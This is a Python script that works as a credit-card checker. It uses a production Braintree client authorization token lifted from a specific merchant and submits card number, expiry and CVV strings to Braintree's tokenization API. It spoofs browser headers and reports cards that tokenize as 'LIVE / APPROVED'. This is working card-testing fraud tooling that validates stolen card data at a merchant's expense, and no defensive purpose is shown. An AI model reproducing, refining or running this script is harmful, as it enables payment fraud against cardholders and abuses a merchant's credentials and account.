"""
braintree.py — Braintree $0 tokenize checker (Fixed: using standard requests).
"""
import json
import uuid
import re
import requests

# ── CONFIG ──
AUTH_FINGERPRINT = "eyJ2ZXJzaW9uIjoxLCJhdXRob3JpemF0aW9uRmluZ2VycHJpbnQiOiJkNTZmMmFhZDZkYjZmYzQ1ZjNjZGU2NTQ2ZjNiZWExN2Y2NDE2ZGQxIiwiY29uZmlnVXJsIjoiaHR0cHM6Ly9hcGkuYnJhaW50cmVlZ2F0ZXdheS5jb20vbWVyY2hhbnRzLzh2eXJkM3N3emM0ZnM4eXkvY2xpZW50X2FwaS92MS9jb25maWd1cmF0aW9uIiwiY2hhbGxlbmdlcyI6W10sImVudmlyb25tZW50IjoicHJvZHVjdGlvbiIsImNsaWVudEFwaVVybCI6Imh0dHBzOi8vYXBpLmJyYWludHJlZWdhdGV3YXkuY29tOjQ0My9tZXJjaGFudHMvOHZ5cmQzc3d6YzRmczh5eS9jbGllbnRfYXBpIiwiYXV0aFVybCI6Imh0dHBzOi8vYXV0aC52ZW5tby5jb20iLCJhc3NldHNVcmwiOiJodHRwczovL2Fzc2V0cy5icmFpbnRyZWVnYXRld2F5LmNvbSIsImF1dGhvcml6YXRpb25UeXBlIjoiVG9rZW4iLCJwYXlwYWxFbmFibGVkIjp0cnVlLCJtZXJjaGFudElkIjoiOHZ5cmQzc3d6YzRmczh5eSIsInZlbm1vIjoib2ZmIn0="

QUERY = """
mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {
  tokenizeCreditCard(input: $input) {
    token
    creditCard { bin brandCode last4 }
  }
}
"""

def _parse_card(card_str):
    parts = re.split(r"[|:/ ]", card_str.strip())
    if len(parts) != 4: return None
    num, mm, yy, cvv = (p.strip() for p in parts)
    num = num.replace(" ", "").replace("-", "")
    if not num.isdigit() or not (13 <= len(num) <= 19): return None
    mm = mm.zfill(2)
    if not mm.isdigit() or not (1 <= int(mm) <= 12): return None
    if len(yy) == 2: yy = "20" + yy
    if not yy.isdigit(): return None
    if not cvv.isdigit() or not (3 <= len(cvv) <= 4): return None
    return num, mm, yy, cvv

def check_one(card_str: str) -> dict:
    """Runs tokenize check. Returns standardized dict."""
    parsed = _parse_card(card_str)
    if not parsed:
        return {"outcome": "declined", "message": "Invalid format", "card": card_str}

    cc, mm, yyyy, cvv = parsed

    body = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "custom",
            "sessionId": str(uuid.uuid4()),
        },
        "query": QUERY,
        "variables": {
            "input": {
                "creditCard": {
                    "number": cc,
                    "expirationMonth": mm,
                    "expirationYear": yyyy,
                    "cvv": cvv,
                },
                "options": {"validate": False},
            }
        },
        "operationName": "TokenizeCreditCard",
    }

    headers = {
        "Authorization": f"Bearer {AUTH_FINGERPRINT}",
        "Braintree-Version": "2018-05-10",
        "Content-Type": "application/json",
        "Origin": "https://assets.braintreegateway.com",
        "Referer": "https://assets.braintreegateway.com/",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    }

    try:
        # Using standard requests to avoid curl_cffi issues
        r = requests.post(
            "https://payments.braintree-api.com/graphql",
            headers=headers,
            json=body,
            timeout=30,
        )
    except Exception as e:
        return {"outcome": "declined", "message": str(e)[:100], "card": card_str}

    if r.status_code != 200:
        return {"outcome": "declined", "message": f"HTTP {r.status_code}", "card": card_str}

    try:
        data = r.json()
    except json.JSONDecodeError:
        return {"outcome": "declined", "message": "Invalid JSON", "card": card_str}

    tcc = data.get("data", {}).get("tokenizeCreditCard")
    if tcc and tcc.get("token"):
        # Successfully tokenized = LIVE / APPROVED
        brand = tcc.get("creditCard", {}).get("brandCode", "unknown")
        last4 = tcc.get("creditCard", {}).get("last4", "****")
        return {"outcome": "approved", "message": f"Tokenized ({brand} ****{last4})", "card": card_str}

    errs = data.get("errors", [])
    err_msg = "Tokenize failed"
    if errs and isinstance(errs, list) and len(errs) > 0:
        err_msg = errs[0].get("message", err_msg)

    lower = err_msg.lower()
    if any(k in lower for k in ("declined", "invalid", "incorrect", "expired")):
        return {"outcome": "declined", "message": err_msg[:150], "card": card_str}
    else:
        return {"outcome": "error", "message": err_msg[:150], "card": card_str}